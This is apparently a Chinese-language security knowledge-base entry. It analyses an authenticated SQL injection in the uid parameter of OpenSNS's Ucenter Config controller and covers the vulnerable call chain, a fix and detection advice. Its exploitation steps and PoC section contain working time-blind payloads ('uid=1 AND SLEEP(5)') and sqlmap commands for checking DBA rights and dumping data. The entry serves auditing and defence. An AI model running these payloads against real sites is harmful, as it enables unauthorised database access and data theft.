---
id: web-generic-sqli-opensns-ucenter-config-uid-needquery
title: OpenSNS Ucenter Config 鉴权后 SQL 注入：uid 经 query_user → getNeedQueryData 直拼进 D('')->query() 原生 SQL
type: scenario
domain: web
path: web/generic/sqli
technique: opensns-ucenter-uid-getneedquerydata-raw-sql
tags:
- php
- opensns
- thinkphp
- sqli
- raw-query-concat
- time-blind
- sqlmap
- cms
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1299
  verified_at: '2026-12-15T08:43:11+08:00'
  notes: 已对照原文与 15 张图核对：ConfigController::_initialize 第 12-17 行 op_t($_GET['uid'])、userInfo→query_user→UserModel::query_user 第 113 行 intval 只判不转、getNeedQueryData 第 71 行 D('')->query() 直拼 uid、调试 SQL 与 sqlmap 时间盲注/--is-dba True/current-db opensns、修复 (int)$uid 均与原文一致；dedup 与 opensns-ucenter-getexpandinfo-uid 入口/sink/payload 均不同，并列保留；原文未标受影响版本，affected_versions 留空正确；未实测
url: /docs/web/generic/sqli/web-generic-sqli-opensns-ucenter-config-uid-needquery/
draft: false
kb_aliases:
- OpenSNS SQL 注入
- OpenSNS Config 控制器 uid 注入
- getNeedQueryData SQL 注入
- OpenSNS query_user uid 注入
- ThinkPHP D('')->query 字符串拼接注入
---

## 一句话结论

OpenSNS（ThinkPHP / OneThink 系）Ucenter 模块 `ConfigController::_initialize()` 从 `$_GET['uid']` 取 uid（仅经 `op_t()` 文本过滤），沿 `userInfo()` → `query_user()` → `UserModel::query_user()` 传下去；`UserModel::query_user()` 第 113 行的 `intval($uid) != 0 ? $uid : get_uid()` 只做判断不回写类型，最终 `getNeedQueryData()` 第 71 行用 `D('')->query()` 把 `$uid` 原样插值进 `... where uid=id and uid={$uid} limit 1`，形成登录后数字上下文 SQL 注入（普通注册账号登录后带 Cookie 跑 sqlmap，时间盲注 payload `uid=1 AND SLEEP(5)`，`--is-dba` 为 True、当前库 `opensns`）。修复为 `$this->userInfo((int)$uid)`。

## 原理

- **调用链**（均来自原文代码截图）：
  1. `Application/Ucenter/Controller/ConfigController.class.php::_initialize()` 第 12-17 行：`if (!is_login()) { $this->error(L('_ERROR_FIRST_LOGIN_')); }` 之后 `$uid = isset($_GET['uid']) ? op_t($_GET['uid']) : is_login(); $this->userInfo($uid);`——uid 可由 GET 直接指定，`op_t()` 过滤后传入。
  2. 同文件 `userInfo($uid = null)` 第 1117 行：`$user_info = query_user(array('avatar128', 'nickname', 'uid', 'space_url', 'score', 'title', 'fans', 'following', 'weibocount', 'rank_link', 'signature'), $uid);`。
  3. `Application/Common/Common/query_user.php::query_user($fields = null, $uid = null)` 第 17-18 行：`$uid = $uid == null ? is_login() : $uid; $info = D('Common/User')->query_user($fields, $uid);`。
  4. `Application/Common/Model/UserModel.class.php::query_user($fields = null, $uid = 0)` 第 113 行：`$uid = (intval($uid) != 0 ? $uid : get_uid());`，第 118 行调用 `$this->getNeedQueryData($user_data, $fields, $uid)`。
  5. 同文件 `getNeedQueryData($user_data, $fields, $uid)` 第 67-71 行：
     ```php
     $need_query = array_intersect($this->table_fields, $fields);
     if (!empty($need_query)) {
         $db_prefix = C('DB_PREFIX');
         $query_results = D('')->query('select ' . implode(',', $need_query) . "
             from {$db_prefix}member, {$db_prefix}ucenter_member where uid=id and uid={$uid} limit 1");
     ```
     `$uid` 未加引号、未转义、直接字符串插值进原生 SQL；`D('')->query()` 是 ThinkPHP 直接执行 SQL 的入口，不做参数绑定/自动加引号，`$uid` 处于数字上下文，后接 `limit 1`。
- **为什么 `intval($uid) != 0` 防不住**：它只是"uid 是否非零"的弱判据，条件成立时赋回的仍是原始字符串 `$uid`，不是 `intval($uid)`。因此 `1 AND SLEEP(5)` 这类以数字开头、`intval()` 为 1 的值整体通过检查并保留注入串。
- **为什么 `op_t()` 防不住**：`op_t()` 是 OneThink 的 HTML/文本层过滤（针对标签/引号等文本上下文威胁），不会去掉数字上下文可用的空格、`AND`、`SLEEP()`、括号等；本注入 payload 不需要引号，过滤后原样进入 SQL。
- **登录门槛**：`_initialize()` 先校验 `is_login()`，未登录会 `error(L('_ERROR_FIRST_LOGIN_'))`；因此需任意普通注册账号登录后带上会话 Cookie（如 `PHPSESSID`）才能触达。
- **调试确认**（原文 0x03）：在 `getNeedQueryData()` 临时加 `print D('')->getlastsql(); print_r($query_results); exit;`，请求 `uid=1 order by 4` 后直接看到拼接 SQL：`select uid,nickname,signature,score1 from ocarter_member, ocarter_ucenter_member where uid=id and uid=1 order by 4 limit 1`（`ocarter_` 为测试环境表前缀），证明 uid 进入 SQL 且无过滤。
- **修复（原文 0x05）**：在 `ConfigController::_initialize()` 调用处改为 `$this->userInfo((int)$uid);`，强制整型化。

## 触发条件

- 目标运行 OpenSNS（ThinkPHP/OneThink 系），Ucenter 模块可访问；
- 存在任意可注册/可登录的普通账号（拿登录 Cookie 即可，无需管理员）；
- `index.php?s=/ucenter/Config/` 的 `uid` GET 参数可控且未打 `(int)` 修复补丁；
- MySQL 后端；无 WAF 拦截 `SLEEP` / `AND` / 空格等特征。

## 利用步骤

1. 访问注册页 `/index.php?s=/ucenter/member/register.html` 注册一个普通账号并登录，取得会话 Cookie（`PHPSESSID` 等）。
2. 带 Cookie 访问 `http://target/index.php?s=/ucenter/Config/&uid=1 order by 4`；如需精确确认 SQL，在 `getNeedQueryData()` 临时加 `print D('')->getlastsql(); print_r($query_results); exit;`（原文调试做法），响应可见拼接后的完整 SQL。
3. 用 sqlmap 带 Cookie 跑时间盲注：
   ```text
   sqlmap.py -u "http://localhost/index.php?s=/ucenter/Config/&uid=1*" \
     --cookie "PHPSESSID=<登录会话>" --batch --technique=T --dbms "mysql"
   ```
   判定结果：`Parameter: #1* (URI)`，`Type: AND/OR time-based blind`，`Title: MySQL >= 5.0.12 AND time-based blind`，`Payload: ...&uid=1 AND SLEEP(5)`。
4. 追加 `--is-dba` → `current user is DBA: True`；追加 `--current-db` → `current database: 'opensns'`；可继续 `--dbs / --tables / --dump` 取数据或尝试文件读写（DBA 权限）。
5. 同类入口（原文 0x06）：`/index.php?s=/ucenter/index/index&uid=10`、`/index.php?s=/ucenter/index/information&uid=10`，同样走 `query_user()` → `getNeedQueryData()` 链路。

## PoC

```text
# 注入 URL（sqlmap 标记 * 放在 uid 值处）
http://localhost/index.php?s=/ucenter/Config/&uid=1*

# 手工时间盲注验证
GET /index.php?s=/ucenter/Config/&uid=1%20AND%20SLEEP(5) HTTP/1.1
Host: target
Cookie: PHPSESSID=<登录会话>

# sqlmap（原文命令形态）
sqlmap.py -u "http://localhost/index.php?s=/ucenter/Config/&uid=1*" \
  --cookie "PHPSESSID=<...>" --batch --technique=T --dbms "mysql" --is-dba --current-db
```

```php
// 漏洞链关键点 1：UserModel::query_user 第 113 行，只校验不转换
$uid = (intval($uid) != 0 ? $uid : get_uid());
// 漏洞链关键点 2：getNeedQueryData 第 71 行，$uid 原样插值
$query_results = D('')->query('select ' . implode(',', $need_query) . "
    from {$db_prefix}member, {$db_prefix}ucenter_member where uid=id and uid={$uid} limit 1");
// 修复：ConfigController::_initialize 第 17 行
$this->userInfo((int)$uid);
```

## 变体与关联

- 同 CMS 另一处 uid 注入：[[web-generic-sqli-opensns-ucenter-getexpandinfo-uid]]（`IndexController::getExpandInfo` → `_profile_group_list` → `getRoleFieldIds` 的 `M('member')->where('uid=' . $uid)`）。两者都源自"uid 未转整型 + 登录用户可控"，但入口（Config vs getExpandInfo）、sink（`D('')->query()` 原生 SQL 字符串插值 vs ThinkPHP `where()` 字符串拼接）、payload 形态（本卡无需闭合括号，`uid=1 AND SLEEP(5)`；那张卡需 `uid=1) AND SLEEP(5)--` 闭合 where 括号）与修复点均不同，属不同注入点，审计时可分别检出。
- 同类入口：`ucenter/index/index&uid=`、`ucenter/index/information&uid=` 也走 `query_user()` 同一链路，审计时按 `query_user()` 的全部调用方批量排查。
- 同框架其它 SQL 注入：[[web-generic-sqli-thinkphp-where-exp-array-injection]]、[[web-generic-sqli-thinkphp-db-where-string-concat-put-id-username]] 等 ThinkPHP where/exp 拼接注入。
- 审计要点：搜索 `intval(...) != 0 ? $x : ...` 这类"只判不转"的三元过滤，以及 `D('')->query(` / `->execute(` 中的字符串插值。

## 检测与防御

- 检测：`index.php?s=/ucenter/Config/` 请求的 `uid` 参数含空格+`AND`/`SLEEP(`/`UNION`/注释符；含 sqlmap `*` 标记；响应时间异常（SLEEP 延时）；报错/调试输出含拼接 SQL。
- 防御：在入口或模型统一 `(int)$uid` 强制转换（如原文修复 `$this->userInfo((int)$uid)`）；改用参数绑定/数组条件（`where(array('uid' => $uid))`）而非 `D('')->query()` 字符串拼接；WAF 对 SLEEP/UNION/注释符做规则；数据库账号最小权限（原文 `--is-dba True`，说明权限过大应降权）；关闭生产环境 SQL 调试输出。
